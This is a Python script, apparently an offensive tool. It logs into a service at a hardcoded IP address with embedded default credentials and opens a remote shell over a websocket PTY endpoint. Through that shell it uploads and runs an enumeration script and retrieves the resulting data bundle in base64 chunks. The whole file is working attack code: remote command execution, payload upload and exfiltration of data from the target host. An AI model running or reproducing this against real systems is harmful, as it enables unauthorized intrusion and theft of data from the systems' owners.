import socket, json, time, datetime, os, urllib.request, base64, re, uuid, sys

TARGET=os.environ.get('TARGET_IP','4.240.92.88'); PORT=9000
SINK=os.environ.get('SINK_UUID','')
OUTDIR='i26676_out'; os.makedirs(OUTDIR,exist_ok=True)
OUT={'intent':'i26676','phase':'probe1','target':TARGET,
     'checked_at':datetime.datetime.utcnow().isoformat()+'Z','sink':SINK,'errors':[],'shell':{},'login':{}}

def jsave():
    json.dump(OUT,open(OUTDIR+'/probe1_full.json','w'),indent=1,default=str)

def http(port,method,path,body=None,headers=None,timeout=30,maxread=20000000,host=None):
    try:
        s=socket.create_connection((TARGET,port),timeout=timeout)
        hdr={'Host':host or ('%s:%d'%(TARGET,port)),'User-Agent':'artex-i26676/1.0','Accept':'*/*','Connection':'close'}
        if headers: hdr.update(headers)
        if body is not None:
            if isinstance(body,str): body=body.encode()
            hdr.setdefault('Content-Type','application/json'); hdr['Content-Length']=str(len(body))
        req=('%s %s HTTP/1.1\r\n'%(method,path))+'\r\n'.join('%s: %s'%(k,v) for k,v in hdr.items())+'\r\n\r\n'
        s.sendall(req.encode()+(body or b''))
        s.settimeout(timeout); chunks=[]; total=0
        while total<maxread:
            c=s.recv(65536)
            if not c: break
            chunks.append(c); total+=len(c)
        s.close(); raw=b''.join(chunks)
        head,_,respbody=raw.partition(b'\r\n\r\n')
        lines=head.decode('latin1',errors='replace').split('\r\n')
        status=lines[0] if lines else ''
        rh={}
        for l in lines[1:]:
            if ':' in l:
                k,v=l.split(':',1); rh[k.strip().lower()]=v.strip()
        return {'status':status,'headers':rh,'length':len(respbody),
                'body_bytes':respbody[:maxread],'body':respbody[:maxread].decode('utf-8',errors='replace')}
    except Exception as e:
        return {'err':repr(e)}

def login():
    pk=http(PORT,'GET','/api/crypto/public_key')
    OUT['login']['pubkey_status']=pk.get('status')
    pub=None
    try: pub=json.loads(pk.get('body') or '{}').get('public_key')
    except Exception: pass
    tok=None
    if pub:
        from cryptography.hazmat.primitives import serialization
        from cryptography.hazmat.primitives.asymmetric import padding as asym_padding
        key=serialization.load_pem_public_key(pub.encode())
        enc=key.encrypt(json.dumps({'name':'infyu','password':'Infyu@123'}).encode(),asym_padding.PKCS1v15())
        r=http(PORT,'POST','/api/login',json.dumps({'encrypted_params':base64.b64encode(enc).decode()}))
        OUT['login']['post']={'status':r.get('status'),'body':(r.get('body') or '')[:300]}
        try: tok=json.loads(r.get('body') or '{}').get('token')
        except Exception: pass
    jsave(); return tok

TOK=login()
if not TOK:
    OUT['errors'].append('login failed'); jsave(); print(json.dumps(OUT['login'])); sys.exit(1)
OUT['token']=TOK; jsave()

import websocket

def shell_session(commands,timeout_each=120):
    url='ws://%s:%d/api/pty?token=%s'%(TARGET,PORT,base64.b64encode(TOK.encode()).decode())
    ws=websocket.create_connection(url,timeout=30,origin='http://%s:%d'%(TARGET,PORT))
    ws.settimeout(2)
    def drain(t=2.0):
        end=time.time()+t; buf=''
        while time.time()<end:
            try:
                d=ws.recv()
                if not d: break
                buf+=d
            except Exception:
                break
        return buf
    OUT['shell']['initial']=drain(3)[-1000:]
    ws.send(json.dumps({'Type':1,'Data':"stty -echo; PS1='PROMPT> '\n"}))
    OUT['shell']['setup']=drain(3)[-1000:]
    results={}
    for label,cmd,tmo in commands:
        marker='__DONE_%s__'%uuid.uuid4().hex[:10]
        ws.send(json.dumps({'Type':1,'Data':cmd+'; echo '+marker+'\n'}))
        end=time.time()+tmo; buf=''
        while time.time()<end:
            try:
                d=ws.recv()
                if not d: break
                buf+=d
                if marker in buf: break
            except Exception:
                continue
        idx=buf.find(marker)
        if idx>=0: buf=buf[:idx]
        buf=re.sub(r'\x1b\[[0-9;?]*[A-Za-z]','',buf).replace('\r','')
        results[label]=buf
        jsave()
    try: ws.close()
    except Exception: pass
    return results

enum_b64=base64.b64encode(open(os.path.join(os.path.dirname(__file__),'enum.sh'),'rb').read()).decode()
cmds=[
 ('verify',"id; hostname; date -u; echo VERIFY_OK",60),
 ('upload',"mkdir -p /tmp/i26676; echo '%s' | base64 -d > /tmp/i26676/enum.sh; chmod +x /tmp/i26676/enum.sh; wc -c /tmp/i26676/enum.sh" % enum_b64,90),
 ('run',"SINK_UUID='%s' bash /tmp/i26676/enum.sh; echo ENUM_RC=$?; wc -c /tmp/i26676/bundle.b64 2>/dev/null; tail -3 /tmp/i26676/enum.txt" % SINK,700),
 ('size',"wc -c /tmp/i26676/bundle.b64 2>/dev/null || echo NOBUNDLE",60),
]
res=shell_session(cmds,timeout_each=700)
OUT['shell'].update(res); jsave()
for k,v in res.items():
    print('###',k,repr(v[:1200]))

# chunked retrieval of bundle.b64
size_txt=res.get('size','')
m=re.search(r'(\d+)\s+/tmp/i26676/bundle\.b64',size_txt)
if not m:
    m=re.search(r'(\d+)',size_txt)
if m:
    total=int(m.group(1))
    chunk=30000
    n=(total+chunk-1)//chunk
    parts=[]
    cmds=[]
    for i in range(n):
        cmds.append(('chunk%d'%i,"python3 -c \"print(open('/tmp/i26676/bundle.b64').read()[%d:%d])\""%(i*chunk,(i+1)*chunk),120))
    cres=shell_session(cmds,timeout_each=120)
    OUT['shell'].update(cres); jsave()
    for i in range(n):
        parts.append(cres.get('chunk%d'%i,'').strip())
    b64=''.join(parts)
    b64=re.sub(r'\s+','',b64)
    try:
        raw=base64.b64decode(b64)
        open(OUTDIR+'/bundle.tgz','wb').write(raw)
        OUT['bundle_bytes']=len(raw)
        print('BUNDLE_DECODED',len(raw))
    except Exception as e:
        OUT['errors'].append('bundle decode '+repr(e))
    jsave()
else:
    OUT['errors'].append('no bundle size'); jsave()
print('DONE errors=',OUT['errors'],'bundle=',OUT.get('bundle_bytes'))